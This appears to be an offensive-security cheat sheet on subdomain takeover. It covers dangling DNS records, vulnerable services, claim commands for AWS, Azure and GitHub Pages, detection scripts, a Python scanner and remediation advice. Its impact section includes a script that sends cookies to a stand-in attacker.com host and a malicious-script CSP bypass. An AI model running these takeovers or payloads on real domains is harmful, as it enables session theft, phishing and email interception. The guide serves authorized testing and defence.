# Subdomain Takeover

## Summary

Subdomain takeover occurs when a subdomain points to an external service (via CNAME, A, NS, or MX records) that has been deprovisioned or is no longer controlled by the domain owner. An attacker can register/claim the abandoned resource on the external service, thereby gaining control of content served on the victim's subdomain. This can be exploited for phishing, cookie theft, credential harvesting, and bypassing security controls tied to the parent domain.

## Tools

| Tool | Description |
|------|-------------|
| [Subjack](https://github.com/haccer/subjack) | Subdomain takeover detection tool |
| [can-i-take-over-xyz](https://github.com/EdOverflow/can-i-take-over-xyz) | Reference list of vulnerable services |
| [Nuclei](https://github.com/projectdiscovery/nuclei) | Vulnerability scanner with takeover templates |
| [subzy](https://github.com/PentestPad/subzy) | Subdomain takeover detection and verification |
| [dnsreaper](https://github.com/punk-security/dnsReaper) | Subdomain takeover tool for multiple providers |
| [tko-subs](https://github.com/anshumanbh/tko-subs) | Detect and take over subdomains |
| [SubOver](https://github.com/Ice3man543/SubOver) | Multi-threaded subdomain takeover detection |
| [CNAME Lookup](https://github.com/JEEVANJGA/cname-lookup) | Bulk CNAME resolution |
| [subfinder](https://github.com/projectdiscovery/subfinder) | Subdomain enumeration |
| [amass](https://github.com/owasp-amass/amass) | Comprehensive subdomain enumeration |
| [httpx](https://github.com/projectdiscovery/httpx) | HTTP probing and fingerprinting |

## How Subdomain Takeover Works

### Dangling CNAME

The most common scenario:

```
1. Organization creates: blog.example.com → CNAME → example.ghost.io
2. Organization sets up a Ghost blog at example.ghost.io
3. Organization cancels Ghost subscription / removes the blog
4. DNS record blog.example.com → CNAME → example.ghost.io REMAINS
5. Attacker creates a Ghost blog and claims "example.ghost.io"
6. blog.example.com now serves attacker-controlled content
```

### Dangling NS Records

More severe — attacker gains full DNS control over the subdomain:

```
1. Organization delegates: dev.example.com → NS → ns1.hostingprovider.com
2. Organization cancels the hosting account
3. NS records for dev.example.com still point to ns1.hostingprovider.com
4. Attacker registers an account with the same hosting provider
5. Attacker claims the DNS zone for dev.example.com
6. Attacker now controls ALL DNS records for dev.example.com
   - Can set A, MX, TXT, CNAME records
   - Can intercept email (MX)
   - Can issue TLS certificates (via DNS-01 challenge)
```

### Dangling MX Records

```
1. mail.example.com → MX → thirdparty-mail.com
2. Organization stops using the mail service
3. Attacker gains control of the MX target
4. Attacker receives all emails sent to @example.com (or the subdomain)
5. Can use received emails for password resets, verification, etc.
```

## Vulnerable Services

### Confirmed Vulnerable (as of 2025)

| Service | CNAME Pattern | Fingerprint (HTTP Response) | Takeover Method |
|---------|--------------|----------------------------|-----------------|
| **GitHub Pages** | `*.github.io` | "There isn't a GitHub Pages site here." | Create repo, add CNAME file |
| **Heroku** | `*.herokuapp.com` / `*.herokudns.com` | "No such app" | `heroku create` + add custom domain |
| **AWS S3** | `*.s3.amazonaws.com` / `*.s3-website-*.amazonaws.com` | "NoSuchBucket" | Create S3 bucket with matching name |
| **Azure** (various) | `*.azurewebsites.net` / `*.cloudapp.azure.com` / `*.trafficmanager.net` / `*.blob.core.windows.net` | "404 Web Site not found" | Create resource with matching name |
| **Shopify** | `shops.myshopify.com` | "Sorry, this shop is currently unavailable." | Create Shopify store, add custom domain |
| **Fastly** | `*.fastly.net` / various | "Fastly error: unknown domain" | Create Fastly service, add domain |
| **Pantheon** | `*.pantheonsite.io` | "404 error unknown site!" | Create site, add custom domain |
| **Fly.io** | `*.fly.dev` | Fly.io default page | Create app with matching hostname |
| **Surge.sh** | `*.surge.sh` | "project not found" | `surge --domain matching.surge.sh` |
| **Readme.io** | `*.readme.io` | "Project doesnt exist... yet!" | Create project, configure CNAME |
| **Ghost** | `*.ghost.io` | "Site not available" | Create Ghost site, add custom domain |
| **Tumblr** | `*.tumblr.com` | "There's nothing here." | Create blog, add custom domain |
| **WordPress.com** | `*.wordpress.com` | "Do you want to register" | Create site, map custom domain |
| **Bitbucket** | `*.bitbucket.io` | "Repository not found" | Create repo with matching name |
| **Cargo** | `*.cargocollective.com` | "404 Not Found" | Create Cargo site |
| **Zendesk** | `*.zendesk.com` | "Help Center Closed" | Claim via Zendesk support |
| **Unbounce** | `unbouncepages.com` | "The requested URL was not found" | Create page, add domain |
| **Strikingly** | `*.strikinglys.com` | Strikingly redirect | Create site, add domain |
| **Agile CRM** | `*.agilecrm.com` | "Sorry, this page is no longer available" | Add custom domain in Agile CRM |

### AWS-Specific Takeover Scenarios

```bash
# S3 Bucket Takeover
# 1. Identify: CNAME points to *.s3.amazonaws.com
dig assets.example.com CNAME
# assets.example.com. CNAME example-assets.s3.amazonaws.com.

# 2. Confirm bucket doesn't exist
curl http://example-assets.s3.amazonaws.com/
# <Error><Code>NoSuchBucket</Code>

# 3. Create the bucket in YOUR AWS account
aws s3 mb s3://example-assets --region us-east-1

# 4. Enable static hosting and upload content
aws s3 website s3://example-assets --index-document index.html
echo "<h1>Subdomain Takeover PoC</h1>" > index.html
aws s3 cp index.html s3://example-assets/

# CloudFront Takeover
# CNAME points to *.cloudfront.net with no matching distribution
aws cloudfront create-distribution --origin-domain-name attacker-bucket.s3.amazonaws.com \
  --default-root-object index.html

# Elastic Beanstalk Takeover
# CNAME points to *.elasticbeanstalk.com
# Create an EB environment with the matching subdomain
```

### Azure-Specific Takeover

```bash
# Azure App Service
# 1. CNAME points to *.azurewebsites.net
dig app.example.com CNAME
# app.example.com. CNAME example-app.azurewebsites.net.

# 2. Verify the app doesn't exist
curl https://example-app.azurewebsites.net
# 404 Web Site not found

# 3. Create a new App Service with the same name
az webapp create --resource-group myRG --plan myPlan --name example-app

# 4. Add the custom domain
az webapp config hostname add --webapp-name example-app \
  --resource-group myRG --hostname app.example.com

# Azure Traffic Manager
# CNAME to *.trafficmanager.net
az network traffic-manager profile create --name example-tm \
  --resource-group myRG --routing-method Priority
```

### GitHub Pages Takeover

```bash
# 1. CNAME points to *.github.io
dig blog.example.com CNAME
# blog.example.com. CNAME exampleorg.github.io.

# 2. The GitHub org/user doesn't have a matching repo
curl http://exampleorg.github.io
# "There isn't a GitHub Pages site here."

# 3. Create the repo (if org doesn't exist, create user/org matching the name)
# Create repo: exampleorg/exampleorg.github.io
# Add CNAME file with content: blog.example.com
echo "blog.example.com" > CNAME
git add CNAME index.html
git commit -m "Takeover PoC"
git push origin main

# 4. Enable GitHub Pages in repo settings
```

## Detection Methodology

### DNS Enumeration

```bash
# Step 1: Enumerate subdomains
subfinder -d example.com -o subdomains.txt
amass enum -passive -d example.com -o subdomains_amass.txt
cat subdomains.txt subdomains_amass.txt | sort -u > all_subs.txt

# Step 2: Resolve CNAME records
while read sub; do
    cname=$(dig +short CNAME "$sub" 2>/dev/null)
    if [ -n "$cname" ]; then
        echo "$sub → $cname"
    fi
done < all_subs.txt > cname_map.txt

# Step 3: Check if CNAME targets are claimable
while IFS='→' read sub cname; do
    # Check if the CNAME target resolves
    result=$(dig +short "$cname" 2>/dev/null)
    if [ -z "$result" ]; then
        echo "[!] DANGLING: $sub → $cname (no resolution)"
    fi
done < cname_map.txt
```

### HTTP Fingerprinting

```bash
# Probe subdomains and look for takeover fingerprints
cat all_subs.txt | httpx -title -status-code -content-length -follow-redirects | \
  grep -iE "NoSuchBucket|no such app|there isn't a github|not found|unknown domain|project not found"

# Using Nuclei with takeover templates
nuclei -l all_subs.txt -t takeovers/ -o takeover_results.txt

# Using subzy for automated detection
subzy run --targets all_subs.txt --hide_fails
```

### DNS Record Analysis

```bash
# Check for dangling NS records
dig NS dev.example.com +short
# If NS servers don't respond or the zone doesn't exist → potential takeover

# Check for dangling MX records
dig MX example.com +short
# Verify each MX target is still controlled by the organization

# Check for dangling A records pointing to deprovisioned IPs
dig A old-app.example.com +short
# Check if the IP belongs to a cloud provider where it can be claimed

# Check for wildcard DNS
dig A random-nonexistent.example.com +short
# If it resolves, wildcard DNS is in place — not a takeover candidate
```

## NS Takeover — Full Domain Control

The most severe form of subdomain takeover:

```bash
# 1. Find subdomains with delegated NS records
dig NS sub.example.com +short
# ns1.deadprovider.com
# ns2.deadprovider.com

# 2. Check if the NS servers respond
dig @ns1.deadprovider.com sub.example.com ANY
# ;; connection timed out — NS servers are dead

# 3. If the provider allows re-registration of DNS zones:
# Register with the provider and claim the zone "sub.example.com"

# 4. Now you control ALL records for sub.example.com:
# - Set A records to your IP
# - Set MX records to intercept email
# - Set TXT records (SPF, DKIM, DMARC bypass)
# - Issue TLS certificates via DNS-01 challenge (Let's Encrypt)
# - Set CAA records

# Impact: complete control over the subdomain
# - Serve any content
# - Intercept email for @sub.example.com
# - Issue valid TLS certificates
# - Bypass same-origin-policy for parent domain cookies
```

## Second-Order Subdomain Takeover

```
# Scenario: The target's application references a subdomain controlled by a third party

# Example 1: JavaScript include from a takeover-able subdomain
<script src="https://cdn.example.com/app.js"></script>
# If cdn.example.com is vulnerable to takeover → supply chain attack

# Example 2: Image/asset loading
<img src="https://assets.example.com/logo.png">
# Takeover assets.example.com → serve tracking pixel, phishing content

# Example 3: OAuth callback
redirect_uri=https://auth.example.com/callback
# Takeover auth.example.com → steal OAuth tokens

# Example 4: Email links
Password reset emails contain links to portal.example.com
# Takeover portal.example.com → harvest credentials
```

## Automated Scanning at Scale

```python
#!/usr/bin/env python3
"""Subdomain takeover scanner — checks CNAME records against known vulnerable services."""

import dns.resolver
import requests
import concurrent.futures
import sys

FINGERPRINTS = {
    "github.io": {
        "cname_contains": "github.io",
        "http_fingerprint": "There isn't a GitHub Pages site here",
        "service": "GitHub Pages"
    },
    "herokuapp.com": {
        "cname_contains": "herokuapp.com",
        "http_fingerprint": "no such app",
        "service": "Heroku"
    },
    "s3.amazonaws.com": {
        "cname_contains": "s3.amazonaws.com",
        "http_fingerprint": "NoSuchBucket",
        "service": "AWS S3"
    },
    "azurewebsites.net": {
        "cname_contains": "azurewebsites.net",
        "http_fingerprint": "404 Web Site not found",
        "service": "Azure App Service"
    },
    "cloudapp.azure.com": {
        "cname_contains": "cloudapp.azure.com",
        "http_fingerprint": "not found",
        "service": "Azure Cloud App"
    },
    "trafficmanager.net": {
        "cname_contains": "trafficmanager.net",
        "http_fingerprint": "not found",
        "service": "Azure Traffic Manager"
    },
    "shopify.com": {
        "cname_contains": "myshopify.com",
        "http_fingerprint": "Sorry, this shop is currently unavailable",
        "service": "Shopify"
    },
    "fastly.net": {
        "cname_contains": "fastly.net",
        "http_fingerprint": "Fastly error: unknown domain",
        "service": "Fastly"
    },
    "ghost.io": {
        "cname_contains": "ghost.io",
        "http_fingerprint": "Site not available",
        "service": "Ghost"
    },
    "pantheonsite.io": {
        "cname_contains": "pantheonsite.io",
        "http_fingerprint": "404 error unknown site",
        "service": "Pantheon"
    },
    "surge.sh": {
        "cname_contains": "surge.sh",
        "http_fingerprint": "project not found",
        "service": "Surge.sh"
    },
    "readme.io": {
        "cname_contains": "readme.io",
        "http_fingerprint": "Project doesnt exist",
        "service": "Readme.io"
    },
    "fly.dev": {
        "cname_contains": "fly.dev",
        "http_fingerprint": "fly.io",
        "service": "Fly.io"
    },
    "tumblr.com": {
        "cname_contains": "tumblr.com",
        "http_fingerprint": "There's nothing here",
        "service": "Tumblr"
    },
    "wordpress.com": {
        "cname_contains": "wordpress.com",
        "http_fingerprint": "Do you want to register",
        "service": "WordPress.com"
    },
    "bitbucket.io": {
        "cname_contains": "bitbucket.io",
        "http_fingerprint": "Repository not found",
        "service": "Bitbucket"
    },
}

def resolve_cname(subdomain):
    """Resolve CNAME record for a subdomain."""
    try:
        answers = dns.resolver.resolve(subdomain, 'CNAME')
        for answer in answers:
            return str(answer.target).rstrip('.')
    except (dns.resolver.NoAnswer, dns.resolver.NXDOMAIN,
            dns.resolver.NoNameservers, dns.exception.Timeout):
        return None

def check_http_fingerprint(subdomain, fingerprint):
    """Check if the HTTP response matches a takeover fingerprint."""
    for scheme in ["https", "http"]:
        try:
            resp = requests.get(f"{scheme}://{subdomain}", timeout=10,
                              allow_redirects=True,
                              headers={"User-Agent": "Mozilla/5.0"})
            if fingerprint.lower() in resp.text.lower():
                return True
        except requests.exceptions.RequestException:
            continue
    return False

def check_subdomain(subdomain):
    """Check a single subdomain for takeover vulnerability."""
    cname = resolve_cname(subdomain)
    if not cname:
        return None

    for key, fp in FINGERPRINTS.items():
        if fp["cname_contains"] in cname:
            if check_http_fingerprint(subdomain, fp["http_fingerprint"]):
                return {
                    "subdomain": subdomain,
                    "cname": cname,
                    "service": fp["service"],
                    "status": "VULNERABLE"
                }
            else:
                return {
                    "subdomain": subdomain,
                    "cname": cname,
                    "service": fp["service"],
                    "status": "CNAME_MATCH (verify manually)"
                }
    return None

def main():
    if len(sys.argv) < 2:
        print(f"Usage: {sys.argv[0]} <subdomains_file>")
        sys.exit(1)

    with open(sys.argv[1]) as f:
        subdomains = [line.strip() for line in f if line.strip()]

    print(f"[*] Scanning {len(subdomains)} subdomains for takeover...")

    with concurrent.futures.ThreadPoolExecutor(max_workers=20) as executor:
        futures = {executor.submit(check_subdomain, s): s for s in subdomains}
        for future in concurrent.futures.as_completed(futures):
            result = future.result()
            if result:
                status = result["status"]
                marker = "[!!!]" if status == "VULNERABLE" else "[?]"
                print(f"{marker} {result['subdomain']} → {result['cname']} "
                      f"({result['service']}) — {status}")

if __name__ == "__main__":
    main()
```

## Impact of Subdomain Takeover

### Cookie Theft

```
# If the parent domain sets cookies with domain=.example.com
# A takeover of ANY subdomain can read those cookies

Set-Cookie: session=abc123; Domain=.example.com; Path=/
# This cookie is sent to evil.example.com (attacker-controlled)

# Attacker's page on evil.example.com:
<script>
fetch("https://attacker.com/steal?cookies=" + encodeURIComponent(document.cookie));
</script>
```

### OAuth Token Theft

```
# If an OAuth flow uses a redirect_uri on the taken-over subdomain:
# 1. Attacker takes over auth.example.com
# 2. OAuth redirect sends token to auth.example.com/callback
# 3. Attacker captures the OAuth token
# 4. Attacker accesses victim's account on the target service
```

### Phishing and Credential Harvesting

```
# Serve a convincing login page on the taken-over subdomain
# Users see a legitimate example.com domain in the URL bar
# Valid TLS certificate can be issued for the subdomain

# Example: Take over portal.example.com
# Serve a login page that mirrors the real one
# Collect credentials and forward to attacker
```

### Email Interception (MX / NS Takeover)

```
# With MX or NS takeover:
# 1. Receive password reset emails
# 2. Intercept verification emails
# 3. Read confidential communications
# 4. Bypass email-based 2FA
```

### Content Security Policy Bypass

```
# If CSP includes the taken-over subdomain as a trusted source:
Content-Security-Policy: script-src 'self' *.example.com

# Attacker hosts malicious JS on evil.example.com
# XSS payloads load scripts from the trusted subdomain
<script src="https://evil.example.com/malicious.js"></script>
```

## Prevention and Remediation

```
1. Remove dangling DNS records promptly when deprovisioning services
2. Monitor DNS records continuously for stale entries
3. Use DNS monitoring tools (e.g., DNSViz, SecurityTrails)
4. Implement subdomain inventory management
5. Set cookies with explicit, narrow Domain scope
6. Use CAA DNS records to restrict certificate issuance
7. Regularly audit external service integrations
8. Automate detection with Nuclei/subzy in CI/CD pipelines
```

## References

- [can-i-take-over-xyz](https://github.com/EdOverflow/can-i-take-over-xyz) — definitive reference for takeover-able services
- [HackTricks - Domain/Subdomain Takeover](https://book.hacktricks.wiki/en/pentesting-web/domain-subdomain-takeover.html)
- [OWASP - Subdomain Takeover](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/02-Configuration_and_Deployment_Management_Testing/10-Test_for_Subdomain_Takeover)
- [PayloadsAllTheThings - Subdomain Takeover](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Subdomain%20Takeover)
- [Detectify - Guide to Subdomain Takeover](https://labs.detectify.com/2014/10/21/hostile-subdomain-takeover-using/)
- [Patrik Hudak - Hostile Subdomain Takeover](https://0xpatrik.com/subdomain-takeover/)
- [Frans Rosen - DNS Delegation Takeover](https://labs.detectify.com/2017/02/22/dns-delegation-takeover/)
